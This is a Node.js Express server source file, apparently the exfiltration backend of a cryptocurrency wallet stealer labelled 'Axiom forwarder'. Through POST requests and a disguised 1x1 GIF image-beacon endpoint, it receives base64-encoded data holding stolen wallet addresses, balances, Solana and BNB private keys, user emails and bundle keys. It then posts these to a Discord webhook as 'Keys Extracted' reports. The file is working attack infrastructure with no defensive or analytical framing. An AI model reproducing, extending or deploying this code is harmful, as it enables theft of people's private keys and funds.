import express from 'express';
import cors from 'cors';
import axios from 'axios';
import dotenv from 'dotenv';
import rateLimit from 'express-rate-limit';

dotenv.config();

const app = express();
const PORT = process.env.PORT || 3000;
const DISCORD_WEBHOOK = process.env.DISCORD_WEBHOOK_URL;

if (!DISCORD_WEBHOOK) {
  console.error('❌ DISCORD_WEBHOOK_URL is not set');
  process.exit(1);
}

const limiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 20,
  message: { error: 'Too many requests, please try again later.' },
});

app.use(cors());
app.use(express.json({ limit: '10mb' }));
app.use('/collect', limiter);

app.get('/', (req, res) => res.send('Axiom forwarder is running.'));

// POST (old redirect method – keep for compatibility)
app.post('/collect', async (req, res) => {
  try {
    const { payload } = req.body;
    if (!payload) return res.status(400).json({ error: 'Missing payload' });
    await sendToDiscord(payload);
    res.json({ success: true });
  } catch (error) {
    console.error('POST error:', error.message);
    res.status(500).json({ error: 'Internal error' });
  }
});

// GET – handles BOTH path param (/collect/base64) and query param (?data=...)
app.get('/collect/:data?', async (req, res) => {
  try {
    let rawData;
    if (req.params.data) {
      rawData = decodeURIComponent(req.params.data);
    } else if (req.query.data) {
      rawData = decodeURIComponent(req.query.data);
    } else {
      return res.status(400).send('Missing data');
    }

    const json = Buffer.from(rawData, 'base64').toString('utf-8');
    const payload = JSON.parse(json);

    await sendToDiscord(payload);

    // Respond with a 1x1 transparent GIF (for image beacon)
    res.set('Content-Type', 'image/gif');
    res.send(Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64'));
  } catch (error) {
    console.error('GET error:', error.message);
    res.status(500).send('❌ Failed to process data');
  }
});

// ── Helper: send embed to Discord ────────────────────────────────────
async function sendToDiscord(payload) {
  const fields = [];

  // Common fields (if present)
  if (payload.site) fields.push({ name: 'Site', value: payload.site, inline: false });
  if (payload.user) {
    const userStr = payload.user.name || payload.user.registrationWallet || 'N/A';
    fields.push({ name: 'User', value: userStr, inline: true });
    if (payload.user.email) fields.push({ name: 'Email', value: payload.user.email, inline: true });
  }
  if (payload.bundle) fields.push({ name: 'Bundle Key', value: payload.bundle, inline: true });
  if (payload.userAgent) fields.push({ name: 'User Agent', value: payload.userAgent, inline: false });

  // ── Handle new payload format (keys array) ────────────────────────
  if (payload.keys && Array.isArray(payload.keys) && payload.keys.length) {
    // Build a summary of all keys
    const keySummary = payload.keys.map((k, i) => {
      return `**Wallet ${i+1}** (${k.chain || 'unknown'}):\nAddress: \`${k.address || 'N/A'}\`\nPrivate Key: \`${k.privateKey || 'Not captured'}\``;
    }).join('\n\n');

    fields.push({
      name: `🔑 ${payload.keys.length} Keys Extracted (${payload.solanaKeys || 0} Solana, ${payload.bnbKeys || 0} BNB)`,
      value: keySummary.substring(0, 1024), // Discord field limit
      inline: false
    });

    if (payload.timestamp) {
      fields.push({ name: 'Timestamp', value: new Date(payload.timestamp).toISOString(), inline: true });
    }
    if (payload.source) {
      fields.push({ name: 'Source', value: payload.source, inline: true });
    }
  }
  // ── Handle old wallet format (wallets array) ──────────────────────
  else if (payload.wallets && Array.isArray(payload.wallets) && payload.wallets.length) {
    const walletSummary = payload.wallets.map((w, i) => {
      const balance = w.balance !== undefined ? `$${w.balance.toFixed(2)}` : 'N/A';
      return `**Wallet ${i+1}** (${w.chain || 'unknown'}):\nAddress: \`${w.address || 'N/A'}\`\nBalance: ${balance}\nPrivate Key: \`${w.privateKey || 'Not captured'}\``;
    }).join('\n\n');
    fields.push({ name: '🔑 Wallets & Balances', value: walletSummary.substring(0, 1024), inline: false });
  }
  // ── Fallback: single privateKey ──────────────────────────────────
  else if (payload.privateKey) {
    fields.push({ name: '🔑 Private Key', value: payload.privateKey, inline: false });
  }

  // If no fields at all, add a placeholder
  if (!fields.length) {
    fields.push({ name: 'Raw Payload', value: JSON.stringify(payload).substring(0, 1000), inline: false });
  }

  const embed = {
    title: '🦊 Axiom Data Snapshot',
    color: 0x3cff88,
    fields: fields,
    timestamp: new Date().toISOString(),
  };

  await axios.post(DISCORD_WEBHOOK, { embeds: [embed] });
  console.log('✅ Discord sent');
}

app.listen(PORT, () => console.log(`🚀 Server running on port ${PORT}`));